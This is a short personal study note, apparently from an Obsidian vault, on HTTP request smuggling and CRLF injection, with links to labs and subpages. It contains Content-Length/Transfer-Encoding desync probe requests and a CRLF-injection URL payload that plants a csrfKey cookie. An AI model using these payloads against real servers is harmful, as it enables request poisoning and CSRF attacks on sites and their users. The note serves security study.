---
tags:
  - security
aliases:
  - HTTP Request Smuggling
  - HTTP Response Splitting
  - HRS
  - CRLF Injection
cssclasses:
---
Abusing [[HTTP 1.1]] and [[HTTP 2.0]] issues to change the size of each request. 
![[HTTP Smuggling-20261129175328078.webp]]
![[HTTP Smuggling-20261129185517500.webp]]
![[HTTP Smuggling-20261129175414850.webp]]
# Detecting
1. Enable non-printable characters in burp suite
2. Send request:
![[HTTP Smuggling-20261129175242830.webp]]
```
Content-Length: 6
Transfer-Encoding: chunked
\r\n
3\r\n
abc\r\n
X
```
Or
```
Content-Length: 6
Transfer-Encoding: chunked
\r\n
0\r\n
\r\n
X
```
# Attacks
```
/?search=test%0d%0aSet-Cookie:%20csrfKey=YOUR-KEY%3b%20SameSite=None
```
- [[CRLF Injection CSRF Example]]
- [[HTTP Smuggling Content Length Transfer Encoding]]
- [[Content Length 0 Desync]]
- [[Expect Header Desync Attack]]
# Labs
- [[Burp Suite CLTE Request Smuggling Lab]]